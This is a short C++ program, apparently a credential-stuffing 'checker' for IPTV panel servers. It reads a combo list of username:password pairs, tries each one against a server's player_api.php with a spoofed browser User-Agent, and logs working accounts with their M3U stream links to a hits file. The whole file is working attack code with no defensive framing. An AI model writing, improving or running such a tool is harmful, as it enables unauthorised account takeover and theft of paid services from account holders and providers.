#include "cpr/api.h"
#include <bits/stdc++.h>
#include <boost/algorithm/string/classification.hpp>
#include <boost/algorithm/string/split.hpp>
#include <boost/algorithm/string/trim.hpp>
#include <cpr/cpr.h>
#include <fmt/core.h>
#include <fmt/format.h>
#include <fstream>
#include <iostream>
#include <nlohmann/json.hpp>
#include <string>

// namespaces
using namespace std;
using namespace fmt;
using namespace cpr;
using namespace boost;
using namespace nlohmann;

// variables
struct UserInput {
  string dns{};
  string combo{};
};

// functions
void coreFun(string dns, string combo);
UserInput getInputs();

int main(int argc, char **argv) {
  UserInput userInput = getInputs();
  coreFun(userInput.dns, userInput.combo);
  return 0;
}

UserInput getInputs() {
  UserInput config;
  cout << " [>] Insira o servidor: ";
  cin >> config.dns;
  cout << " [>] Insira o combo: ";
  cin >> config.combo;
  return config;
}

void coreFun(string dns, string combo) {
  const string GREEN = "\033[32m";
  const string RED = "\033[31m";
  const string RESET = "\033[0m";
  string lines{};
  ifstream pcombo(combo);
  ofstream fs("hits.txt", ios::app);
  while (getline(pcombo, lines)) {
    boost::trim(lines);
    if (lines.empty())
      continue;

    size_t colon_pos = lines.find(':');
    if (colon_pos == string::npos)
      continue;

    string user = lines.substr(0, colon_pos);
    string pass = lines.substr(colon_pos + 1);
    string url = format("http://{}/player_api.php", dns);
    Response r = cpr::Get(
        cpr::Url{url}, cpr::Parameters{{"username", user}, {"password", pass}},
        cpr::Timeout{3000},
        cpr::Header{
            {"User-Agent",
             "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
             "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"},
            {"Accept", "*/*"},
            {"Content-Type", "application/x-www-form-urlencoded"},
            {"Connection", "Keep-Alive"},
            {"Accept-Encoding", "gzip"},
            {"Pragma", "no-cache"}});
    if (r.text.find("\"status\":\"Active\"") != string::npos) {
      string m3u_link =
          format("http://{}/get.php?username={}&password={}&type=m3u_plus", dns,
                 user, pass);
      string hits = format(R"(
[>_C++Scan _--
:: username: {}
:: password: {}
:: link_m3u: {}
 
)",
                           user, pass, m3u_link);
      fs << hits << flush;
      cout << GREEN << hits << RESET;
    } else {
      cout << "[DEBUG] Response code: " << r.status_code
           << " | Text: " << r.text << endl;
      cout << RED << "[-] Bad Combo: " << user << ":" << pass << RESET << endl;
    }
  }
  fs.close();
  pcombo.close();
}
